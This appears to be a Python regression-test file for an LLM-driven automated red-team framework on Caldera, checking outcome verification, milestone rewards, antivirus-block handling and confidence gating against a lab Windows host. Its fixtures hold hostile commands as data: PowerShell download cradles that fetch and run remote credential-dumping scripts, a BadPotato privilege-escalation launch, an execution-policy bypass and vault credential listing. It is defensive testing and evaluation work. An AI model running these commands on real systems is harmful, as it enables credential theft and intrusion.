"""Regression tests for all fixes from Caldera run path_parallel_20261228-134802 (B1-B7).

Covers:
  1. Per-ability / tactic / stderr / zero-result outcome verification (outcome_ok & evaluate_outcome).
  2. M3 attribute fix (m3_priv_or_cred) + separation of initial_privilege from gained privilege/creds.
  3. AV-block family + IEX download-cradle command-pattern blocking & clean AbilityMemory persistence.
  4. Explicit Local LLM confidence gate policy without Tier 3 API LLM (truthful confident logging).
  5. Silent command empty-output policy + safe allowlisted follow-up verification.
  6. End-to-end replay of the 10-step path_parallel_20261228-134802 scenario.
"""
from __future__ import annotations

import io
import json
import queue
import tempfile
import threading
import unittest
from pathlib import Path

from red.caldera.ability_memory import (
    AbilityMemory,
    AbilityRule,
    command_families,
    evaluate_outcome,
    family_key,
    outcome_ok,
)
from red.caldera.audit import AuditChain, verify_audit_log
from red.caldera.models import PotentialLink
from red.caldera.stage_pipeline import (
    KillChainPath,
    KillChainStep,
    LocalLLMSelector,
    PathWorker,
    TechniqueAgentPool,
    parse_kill_chain_paths,
)
from red.caldera.state_manager import (
    AV_BLOCK_PENALTY,
    MILESTONE_M1_BONUS,
    MILESTONE_M2_BONUS,
    MILESTONE_M3_BONUS,
    STEP_COST,
    STEP_SUCCESS_BONUS,
    EnvironmentStateManager,
)
from red.llm.fake import FakeLLM
from tests.test_stage_pipeline import _FakeCalderaClient


def _mk_link(
    aid: str,
    name: str,
    tactic: str = 'discovery',
    technique: str = 'T1082',
    command: str = 'Write-Output ok',
    privilege: str = '',
) -> PotentialLink:
    return PotentialLink(
        paw='paw-win11',
        ability_id=aid,
        executor='psh',
        command=command,
        tactic=tactic,
        technique_id=technique,
        name=name,
        target='DESKTOP-WIN11',
        platform='windows',
        privilege=privilege,
    )


class OutcomeVerificationTests(unittest.TestCase):
    def test_handoff_required_outcome_ok_cases(self):
        # Case 1: MpCmdRun Failed with hr = 0x80508023 -> False
        self.assertFalse(outcome_ok(
            '0',
            r'Scan starting... CmdTool: Failed with hr = 0x80508023. Check C:\Users\victim\AppData\Local\Temp\MpCmdRun.log',
        ))
        # Case 2: vaultcmd No credentials -> False
        self.assertFalse(outcome_ok(
            '0',
            'Credentials in vault: Windows Credentials No credentials',
        ))
        # Case 3: 0 open ports + [stderr] Get-content -> False
        self.assertFalse(outcome_ok(
            '0',
            'There were a total of 0 open ports out of 0 ports tested. [stderr] Get-content :',
        ))
        # Case 4: get-smbshare real output -> True
        self.assertTrue(outcome_ok(
            '0',
            r'Name ScopeName Path Description ---- --------- ---- ----------- ADMIN$ * C:\WINDOWS Remote Admin C$ * C:\ Default share IPC$ * Remote IPC',
        ))
        # Case 5: status 0 with empty output -> False for generic outcome_ok; indeterminate for silent commands
        self.assertFalse(outcome_ok('0', ''))
        ev_silent = evaluate_outcome(
            '0',
            '',
            ability_id='0424ccb447bfa66b94162266f55ecd52',
            command='Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope LocalMachine',
        )
        self.assertFalse(ev_silent.ok)
        self.assertEqual(ev_silent.state, 'unverified_silent')
        self.assertTrue(ev_silent.needs_verification)
        self.assertEqual(ev_silent.verify_hint, 'Get-ExecutionPolicy -List')
        # Case 6: status 1 -> False
        self.assertFalse(outcome_ok('1', 'anything'))

    def test_stderr_with_status_zero_fails_unless_benign_clixml_or_warnings(self):
        ev_err = evaluate_outcome('0', 'Partial line\n[stderr] Get-Content : Cannot find path')
        self.assertFalse(ev_err.ok)
        self.assertEqual(ev_err.reason, 'stderr_error')

        ev_warn_ok = evaluate_outcome(
            '0',
            'ADMIN$ C:\\WINDOWS\n[stderr] WARNING: Using default scope\n12:34:56 completed',
        )
        self.assertTrue(ev_warn_ok.ok)

        ev_clixml_ok = evaluate_outcome(
            '0',
            'ADMIN$ C:\\WINDOWS\n[stderr] #< CLIXML\n<Objs><S S="progress">done</S></Objs>',
        )
        self.assertTrue(ev_clixml_ok.ok)

        ev_clixml_err = evaluate_outcome(
            '0',
            'Header\n[stderr] #< CLIXML\n<Objs><S S="Error">Fatal failure</S></Objs>',
        )
        self.assertFalse(ev_clixml_err.ok)

    def test_per_ability_required_keywords_and_tactic_zero_result_checks(self):
        # Known vaultcmd ability requires real credential fields, not just a banner
        self.assertFalse(outcome_ok(
            '0',
            'Credentials in vault: Windows Credentials',
            ability_id='6bbb6f8b1db42e2c2c79892e8c31feb3',
            tactic='credential-access',
        ))
        self.assertTrue(outcome_ok(
            '0',
            'Credentials in vault: Windows Credentials\nResource: target=lab\nIdentity: Administrator',
            ability_id='6bbb6f8b1db42e2c2c79892e8c31feb3',
            tactic='credential-access',
        ))
        # Custom per-ability rule via ability_rules
        custom = {'custom-1': AbilityRule(required_keywords=('secret_token',))}
        self.assertFalse(outcome_ok('0', 'nothing relevant', ability_id='custom-1', ability_rules=custom))
        self.assertTrue(outcome_ok('0', 'found SECRET_TOKEN=abc', ability_id='custom-1', ability_rules=custom))
        # Tactic-level zero-result rejection (and NO false negatives on valid summaries with 0!)
        self.assertFalse(outcome_ok('0', '0 hosts reachable', tactic='discovery'))
        self.assertTrue(outcome_ok('0', '0 services stopped, 142 services running', tactic='discovery'))
        self.assertTrue(outcome_ok('0', '0 items skipped, 14 items found', tactic='discovery'))
        self.assertFalse(outcome_ok('0', 'Vault is empty', tactic='credential-access'))


class MilestoneAndPrivilegeTests(unittest.TestCase):
    def test_initial_elevated_agent_does_not_pay_m3_on_discovery(self):
        st = EnvironmentStateManager(['DESKTOP-WIN11'], initial_privilege='Elevated')
        smb = _mk_link(
            '07b8feaeff9b3b5f4b7cc0cedd01fe9a',
            'Network Share Discovery PowerShell',
            tactic='discovery',
            technique='T1135',
            command='get-smbshare',
        )
        v = st.evaluate_and_record(
            'path_1', 1, 'stage1', 's1_1', smb, 'local_llm', '0',
            r'Name ScopeName Path Description ADMIN$ * C:\WINDOWS C$ * C:\ IPC$ *',
        )
        self.assertTrue(v.step_succeeded)
        # Only M1 (+5.0) paid — NOT M3 (+15.0)!
        self.assertAlmostEqual(v.reward, STEP_COST + STEP_SUCCESS_BONUS + MILESTONE_M1_BONUS, places=4)
        snap = st.snapshot()
        self.assertTrue(snap['initial_elevated'])
        self.assertTrue(snap['elevated'])
        self.assertFalse(snap['priv_gained'])
        self.assertFalse(snap['cred_gained'])
        self.assertEqual(snap['milestones']['flags'], {
            'M1_recon': True,
            'M2_advance': False,
            'M3_priv_or_cred': False,
            'M4_impact': False,
        })

    def test_verified_credential_access_unlocks_m3_priv_or_cred_once(self):
        st = EnvironmentStateManager(['DESKTOP-WIN11'], initial_privilege='Elevated')
        vault = _mk_link(
            '6bbb6f8b1db42e2c2c79892e8c31feb3',
            'Enumerate credentials using vaultcmd.exe',
            tactic='credential-access',
            technique='T1555',
            command='vaultcmd /listcreds:"Windows Credentials" /all',
        )
        # False credential attempt ("No credentials") must NOT unlock M2 or M3
        v_false = st.evaluate_and_record(
            'path_1', 1, 'stage2', 's2_1', vault, 'local_llm', '0',
            'Credentials in vault: Windows Credentials No credentials',
        )
        self.assertFalse(v_false.step_succeeded)
        self.assertFalse(st.milestones.m3_priv_or_cred)
        self.assertFalse(st.milestones.m2_advance)

        # Verified credential output MUST unlock M1 + M2 + M3 via m3_priv_or_cred
        v_ok = st.evaluate_and_record(
            'path_2', 2, 'stage2', 's2_1', vault, 'local_llm', '0',
            'Credentials in vault: Windows Credentials\nResource: lab\nIdentity: victim',
        )
        self.assertTrue(v_ok.step_succeeded)
        self.assertTrue(st.milestones.m3_priv_or_cred)
        self.assertTrue(st.cred_gained)
        self.assertAlmostEqual(
            v_ok.reward,
            STEP_COST + STEP_SUCCESS_BONUS + MILESTONE_M1_BONUS + MILESTONE_M2_BONUS + MILESTONE_M3_BONUS,
            places=4,
        )


class AvFamilyBlockingTests(unittest.TestCase):
    def test_av_block_suppresses_same_family_and_iex_download_cradle_siblings(self):
        with tempfile.TemporaryDirectory() as tmp:
            mem_path = Path(tmp) / 'ability_outcomes.json'
            mem = AbilityMemory(path=mem_path)
            st = EnvironmentStateManager(['DESKTOP-WIN11'], ability_memory=mem)

            n7 = _mk_link(
                '751582cf09624f6d66d1755e681641b8',
                'Dump credentials from Windows Credential Manager With PowerShell [windows Credentials]',
                tactic='credential-access',
                technique='T1555',
                command="IEX (IWR 'https://raw.githubusercontent.com/example/GetCredmanCreds.ps1' -UseBasicParsing); Get-PasswordVaultCredentials -Force",
            )
            n10 = _mk_link(
                '2c078668c470edc76c94c695782fbcfa',
                'WinPwn - Loot local Credentials - powerhell kittie',
                tactic='credential-access',
                technique='T1078.003',
                command="iex(new-object net.webclient).downloadstring('https://raw.githubusercontent.com/example/WinPwn.ps1'); obfuskittiedump",
            )
            clean = _mk_link(
                '07b8feaeff9b3b5f4b7cc0cedd01fe9a',
                'Network Share Discovery PowerShell',
                tactic='discovery',
                technique='T1135',
                command='get-smbshare',
            )

            self.assertIn('cmd_family:iex_download_cradle', command_families(n7.command))
            self.assertIn('cmd_family:iex_download_cradle', command_families(n10.command))
            self.assertEqual(command_families(clean.command), frozenset())

            # Simulate AV block on n7 (even with status '0' edge case, AbilityMemory must NOT record ok!)
            v_av = st.evaluate_and_record(
                'path_4', 4, 'stage2', 's2_1', n7, 'local_llm', '1',
                '[stderr] This script contains malicious content and has been blocked by your antivirus software.',
            )
            self.assertFalse(v_av.step_succeeded)
            self.assertTrue(v_av.av_blocked)
            self.assertAlmostEqual(v_av.reward, STEP_COST + AV_BLOCK_PENALTY, places=4)
            self.assertIn('cmd_family:iex_download_cradle', st.blocked_families)
            self.assertIn(family_key(n7.name, fallback=n7.ability_id), st.blocked_families)
            self.assertEqual(mem.stats(n7.ability_id), (0, 1))

            # n10 (WinPwn IEX downloadstring) MUST now be filtered out on another path!
            elig = st.filter_eligible_links([n7, n10, clean], 'path_5', 's3_1')
            self.assertEqual([l.ability_id for l in elig], [clean.ability_id])

    def test_atomic_missing_placeholder_in_failed_command_blocks_further_atomic_links(self):
        st = EnvironmentStateManager(['DESKTOP-WIN11'])
        n6 = _mk_link(
            '560f988b54a97554abddc93913aeb6e7',
            'Bad Potato',
            tactic='privilege-escalation',
            technique='T1134.001',
            command=r'cd "PathToAtomicsFolder\..\ExternalPayloads"; Start-Process .\BadPotato.exe',
        )
        other_atomic = _mk_link(
            'atomic-2',
            'Another Atomic Tool',
            tactic='privilege-escalation',
            command=r'cd "PathToAtomicsFolder\..\ExternalPayloads"; .\Other.exe',
        )
        clean = _mk_link('clean-1', 'Clean Check', tactic='privilege-escalation', command='whoami /priv')

        # Notice stderr omits the literal word "PathToAtomicsFolder", just like the real run!
        st.evaluate_and_record(
            'path_2', 2, 'stage2', 's2_1', n6, 'local_llm', '1',
            r'[stderr] Start-Process : This command cannot be run due to the error: The system cannot find the file specified. ... \ExternalPayloads',
        )
        self.assertTrue(st.atomic_missing)
        elig = st.filter_eligible_links([other_atomic, clean], 'path_3', 's2_1')
        self.assertEqual([l.ability_id for l in elig], ['clean-1'])


class LocalLLMGatePolicyTests(unittest.TestCase):
    def test_no_tier3_strict_by_default_and_truthful_logging_on_explicit_override(self):
        state = EnvironmentStateManager(['DESKTOP-WIN11'])
        links = [_mk_link('a1', 'Vault Enum', 'credential-access')]
        path_ctx = parse_kill_chain_paths('', 'assess host', num_paths=1)[0]
        step = path_ctx.stages['stage2'][0]
        low_llm = FakeLLM(responder=lambda _: 'ACTION: 0', confidence=0.4291)

        # Default: strict gate rejects 0.4291 < 0.60 even without Tier 3
        sel_strict = LocalLLMSelector(low_llm, min_confidence=0.60)
        _, _, allowed_strict, info_strict = sel_strict.select(
            links, 'stage2', state, path_ctx, step, 1, 10, has_tier3_fallback=False,
        )
        self.assertFalse(allowed_strict)
        self.assertFalse(info_strict['confident'])
        self.assertFalse(info_strict['low_conf_override'])
        self.assertIn('low_confidence', info_strict['reason'])

        # Explicit opt-in flag: allows execution without Tier 3, but NEVER claims confident=True!
        sel_override = LocalLLMSelector(low_llm, min_confidence=0.60, allow_low_conf_without_tier3=True)
        pick, feat, allowed_ov, info_ov = sel_override.select(
            links, 'stage2', state, path_ctx, step, 1, 10, has_tier3_fallback=False,
        )
        self.assertTrue(allowed_ov)
        self.assertEqual(pick.ability_id, 'a1')
        self.assertIsNotNone(feat)
        self.assertFalse(info_ov['confident'])
        self.assertTrue(info_ov['low_conf_override'])
        self.assertEqual(info_ov['confidence_mode'], 'direct_no_tier3_low_conf_override')
        self.assertIn('low_confidence_override', info_ov['warning'])

        # require_logprobs=True with missing logprobs (confidence=None) MUST NOT be bypassed by override
        no_lp_llm = FakeLLM(responder=lambda _: 'ACTION: 0', confidence=None)
        sel_req_lp = LocalLLMSelector(
            no_lp_llm, min_confidence=0.60, require_logprobs=True, allow_low_conf_without_tier3=True,
        )
        _, _, allowed_lp, info_lp = sel_req_lp.select(
            links, 'stage2', state, path_ctx, step, 1, 10, has_tier3_fallback=False,
        )
        self.assertFalse(allowed_lp)
        self.assertEqual(info_lp['reason'], 'missing_logprobs')
        self.assertFalse(info_lp['low_conf_override'])


class SilentCommandVerificationTests(unittest.TestCase):
    def test_silent_command_unverified_does_not_penalize_or_pollute_memory(self):
        with tempfile.TemporaryDirectory() as tmp:
            mem_path = Path(tmp) / 'ability_outcomes.json'
            mem = AbilityMemory(path=mem_path)
            st = EnvironmentStateManager(['DESKTOP-WIN11'], ability_memory=mem)
            n4 = _mk_link(
                '0424ccb447bfa66b94162266f55ecd52',
                'Change Powershell Execution Policy to Bypass',
                tactic='defense-evasion',
                technique='T1112',
                command='Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope LocalMachine',
            )
            v = st.evaluate_and_record('path_3', 3, 'stage2', 's2_1', n4, 'local_llm', '0', '')
            self.assertFalse(v.step_succeeded)
            self.assertTrue(v.needs_verification)
            self.assertEqual(v.outcome_state, 'unverified_silent')
            self.assertEqual(v.reason, 'empty_output_needs_verification')
            self.assertEqual(v.verify_hint, 'Get-ExecutionPolicy -List')
            # Neutral step cost only (no EXEC_FAIL_PENALTY, no false success bonus)
            self.assertAlmostEqual(v.reward, STEP_COST, places=4)
            # Memory did NOT count it as error or ok
            self.assertEqual(mem.stats(n4.ability_id), (0, 0))
            saved = json.loads(mem_path.read_text(encoding='utf-8'))
            self.assertEqual(saved[n4.ability_id]['unverified'], 1)
            # Planner/Tier 3 error_block STILL receives context that it ran and needs verification
            ctx = st.build_llm_context('path_3', 's2_1')
            self.assertIn('empty_output_needs_verification', ctx['error_block'])
            self.assertIn('Get-ExecutionPolicy -List', ctx['error_block'])

        # Non-silent Windows commands (reg add, schtasks /create) with empty output stay hard failures
        ev_reg = evaluate_outcome('0', '', command='reg add HKCU\\Software\\Test /v k /d 1 /f')
        self.assertEqual(ev_reg.state, 'fail')
        self.assertEqual(ev_reg.reason, 'empty_output')
        ev_task = evaluate_outcome('0', '', command='schtasks /create /tn Test /tr calc.exe /sc once /st 00:00')
        self.assertEqual(ev_task.state, 'fail')

    def test_path_worker_auto_verifies_silent_command_via_curated_discovery_and_audits_it(self):
        n4 = _mk_link(
            '0424ccb447bfa66b94162266f55ecd52',
            'Change Powershell Execution Policy to Bypass',
            tactic='defense-evasion',
            technique='T1112',
            command='Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope LocalMachine',
        )
        # Decoy write ability whose title contains "Execution Policy" MUST NOT be chosen as a verifier!
        decoy_write = _mk_link(
            'decoy-write-ep',
            'Modify Execution Policy via Registry',
            tactic='defense-evasion',
            technique='T1112',
            command='Set-ItemProperty HKLM:\\Software\\Policies ExecutionPolicy Unrestricted',
        )
        verifier = _mk_link(
            'verify-execpol',
            'Check PowerShell Execution Policy',
            tactic='discovery',
            technique='T1082',
            command='Get-ExecutionPolicy -List',
        )

        def run_case(verify_output: str, curated_ids=None):
            mem = AbilityMemory()
            st = EnvironmentStateManager(['DESKTOP-WIN11'], ability_memory=mem)
            client = _FakeCalderaClient(
                [decoy_write, n4, verifier],
                lambda aid, _: ('0', '') if aid == n4.ability_id else ('0', verify_output),
            )
            pool = TechniqueAgentPool(
                local_llm_selector=LocalLLMSelector(FakeLLM(responder=lambda _: 'ACTION: 0', confidence=0.95)),
            )
            steps_buf = io.StringIO()
            worker = PathWorker(
                worker_id='worker_1',
                make_client=lambda: client,
                paw='paw-win11',
                lab_hosts=('DESKTOP-WIN11',),
                state=st,
                technique_pool=pool,
                path_queue=queue.Queue(),
                feedback_queue=queue.Queue(),
                stop_event=threading.Event(),
                stop_file=None,
                log_lock=threading.Lock(),
                steps_file=steps_buf,
                timeline_file=io.StringIO(),
                audit_chain=AuditChain(),
                curated_ids=curated_ids,
                log=lambda *_: None,
            )
            path_ctx = KillChainPath(
                'path_3', 3, 'evasion', 'bypass policy',
                stages={'stage1': [], 'stage2': [KillChainStep('s2_1', 'stage2', 'bypass execution policy', focus_terms=('powershell', 'bypass'))], 'stage3': []},
            )
            outcome = worker.run_step(client, 'op-1', path_ctx, path_ctx.steps[0], True, True)
            return outcome, mem, client, worker, steps_buf.getvalue()

        out_ok, mem_ok, cli_ok, w_ok, log_ok = run_case(
            'Scope ExecutionPolicy\nLocalMachine Bypass',
            curated_ids=frozenset({n4.ability_id, verifier.ability_id}),
        )
        self.assertTrue(out_ok.succeeded)
        self.assertEqual(cli_ok.submitted, [n4.ability_id, verifier.ability_id])
        self.assertEqual(w_ok.stats['total_executions'], 2)
        self.assertEqual(mem_ok.stats(n4.ability_id), (1, 0))
        # Verify hash-chained steps.jsonl includes BOTH the silent_verify entry and main step cleanly
        with tempfile.TemporaryDirectory() as tmp:
            p = Path(tmp) / 'steps.jsonl'
            p.write_text(log_ok, encoding='utf-8')
            valid, count, detail = verify_audit_log(p)
            self.assertTrue(valid, detail)
            self.assertEqual(count, 2)
            sources = [json.loads(ln)['source'] for ln in log_ok.splitlines() if ln.strip()]
            self.assertIn('silent_verify', sources)

        # If verifier is outside curated_ids, it MUST NOT run (stays unverified_silent)
        out_uncurated, mem_unc, cli_unc, _, _ = run_case(
            'Scope ExecutionPolicy\nLocalMachine Bypass',
            curated_ids=frozenset({n4.ability_id}),
        )
        self.assertFalse(out_uncurated.succeeded)
        self.assertEqual(cli_unc.submitted, [n4.ability_id])
        self.assertEqual(mem_unc.stats(n4.ability_id), (0, 0))

        out_fail, mem_fail, cli_fail, _, _ = run_case(
            'Scope ExecutionPolicy\nLocalMachine Restricted',
            curated_ids=frozenset({n4.ability_id, verifier.ability_id}),
        )
        self.assertFalse(out_fail.succeeded)
        self.assertIn('silent_verification_failed', out_fail.reason)
        self.assertEqual(cli_fail.submitted, [n4.ability_id, verifier.ability_id])
        self.assertEqual(mem_fail.stats(n4.ability_id), (0, 1))


class Run20261228ReplayRegressionTest(unittest.TestCase):
    def test_exact_10_step_run_has_zero_false_successes_and_zero_false_milestones(self):
        mem = AbilityMemory()
        st = EnvironmentStateManager(['DESKTOP-WIN11'], initial_privilege='Elevated', ability_memory=mem)

        n1 = _mk_link('9d3edb94f179ac6e4325299abeba1c38', 'System Network Connections Discovery via PowerShell', 'discovery', 'T1049', 'Get-NetTCPConnection | ForEach-Object {; [pscustomobject]@{; }')
        n2 = _mk_link('c9468d23417e2c44e58b0b52207982bd', 'Enumerate Windows Defender exclusion paths via MpCmdRun.exe', 'discovery', 'T1518.001', 'MpCmdRun.exe -Scan -ScanType 3')
        n3 = _mk_link('0f71239648cb900b0ed70caef278a317', 'List Open Egress Ports', 'discovery', 'T1016', '$ports = Get-content "88a14d_top-128.txt"')
        n4 = _mk_link('0424ccb447bfa66b94162266f55ecd52', 'Change Powershell Execution Policy to Bypass', 'defense-evasion', 'T1112', 'Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope LocalMachine')
        n5 = _mk_link('07b8feaeff9b3b5f4b7cc0cedd01fe9a', 'Network Share Discovery PowerShell', 'discovery', 'T1135', 'get-smbshare')
        n6 = _mk_link('560f988b54a97554abddc93913aeb6e7', 'Bad Potato', 'privilege-escalation', 'T1134.001', r'cd "PathToAtomicsFolder\..\ExternalPayloads"; Start-Process .\BadPotato.exe')
        n7 = _mk_link('751582cf09624f6d66d1755e681641b8', 'Dump credentials from Windows Credential Manager With PowerShell', 'credential-access', 'T1555', "IEX (IWR 'https://raw.githubusercontent.com/example/GetCredmanCreds.ps1' -UseBasicParsing)")
        n9 = _mk_link('6bbb6f8b1db42e2c2c79892e8c31feb3', 'Enumerate credentials from Windows Credential Manager using vaultcmd.exe', 'credential-access', 'T1555', 'vaultcmd /listcreds:"Windows Credentials" /all')
        n10 = _mk_link('2c078668c470edc76c94c695782fbcfa', 'WinPwn - Loot local Credentials - powerhell kittie', 'credential-access', 'T1078.003', "iex(new-object net.webclient).downloadstring('https://raw.githubusercontent.com/example/WinPwn.ps1')")

        v1 = st.evaluate_and_record('path_1', 1, 'stage1', 's1', n1, 'local_llm', '1', '[stderr] The hash literal was incomplete.')
        v2 = st.evaluate_and_record('path_2', 2, 'stage1', 's1', n2, 'local_llm', '0', r'Scan starting... CmdTool: Failed with hr = 0x80508023. Check C:\Users\victim\AppData\Local\Temp\MpCmdRun.log')
        v3 = st.evaluate_and_record('path_3', 3, 'stage1', 's1', n3, 'local_llm', '0', 'There were a total of 0 open ports out of 0 ports tested. [stderr] Get-content :')
        v4 = st.evaluate_and_record('path_3', 3, 'stage2', 's2', n4, 'local_llm', '0', '')
        v5 = st.evaluate_and_record('path_4', 4, 'stage1', 's1', n5, 'local_llm', '0', r'Name ScopeName Path Description ADMIN$ * C:\WINDOWS C$ * C:\ IPC$ *')
        v6 = st.evaluate_and_record('path_2', 2, 'stage2', 's2', n6, 'local_llm', '1', '[stderr] Start-Process : This command cannot be run due to the error: The system cannot find the file specified.')
        v7 = st.evaluate_and_record('path_4', 4, 'stage2', 's2', n7, 'local_llm', '1', '[stderr] This script contains malicious content and has been blocked by your antivirus software.')
        v8 = st.evaluate_and_record('path_5', 5, 'stage1', 's1', n5, 'local_llm', '0', r'Name ScopeName Path Description ADMIN$ * C:\WINDOWS C$ * C:\ IPC$ *')
        v9 = st.evaluate_and_record('path_5', 5, 'stage2', 's2', n9, 'local_llm', '0', 'Credentials in vault: Windows Credentials No credentials')

        # Exact ground-truth verdicts
        self.assertFalse(v1.step_succeeded)
        self.assertFalse(v2.step_succeeded)  # fixed false success
        self.assertFalse(v3.step_succeeded)  # fixed false success
        self.assertFalse(v4.step_succeeded)
        self.assertTrue(v4.needs_verification)  # silent command, not hard error
        self.assertTrue(v5.step_succeeded)   # true success (M1 paid here, NOT at n2!)
        self.assertAlmostEqual(v5.reward, STEP_COST + STEP_SUCCESS_BONUS + MILESTONE_M1_BONUS, places=4)
        self.assertFalse(v6.step_succeeded)
        self.assertFalse(v7.step_succeeded)
        self.assertTrue(v8.step_succeeded)   # true success (M1 NOT paid twice)
        self.assertAlmostEqual(v8.reward, STEP_COST + STEP_SUCCESS_BONUS, places=4)
        self.assertFalse(v9.step_succeeded)  # fixed false success

        # n10 (IEX downloadstring) MUST be blocked before execution after n7 AV block!
        self.assertEqual(st.filter_eligible_links([n10], 'path_5', 's3'), [])

        # Zero false successes recorded in AbilityMemory for n2, n3, n9
        self.assertEqual(mem.stats(n2.ability_id), (0, 1))
        self.assertEqual(mem.stats(n3.ability_id), (0, 1))
        self.assertEqual(mem.stats(n9.ability_id), (0, 1))
        self.assertEqual(mem.stats(n4.ability_id), (0, 0))  # unverified silent -> no error pollution
        self.assertEqual(mem.stats(n5.ability_id), (2, 0))

        # Only M1_recon unlocked (0 false M2/M3 milestone bonuses!)
        self.assertEqual(st.milestones.summary()['flags'], {
            'M1_recon': True,
            'M2_advance': False,
            'M3_priv_or_cred': False,
            'M4_impact': False,
        })


if __name__ == '__main__':
    unittest.main()
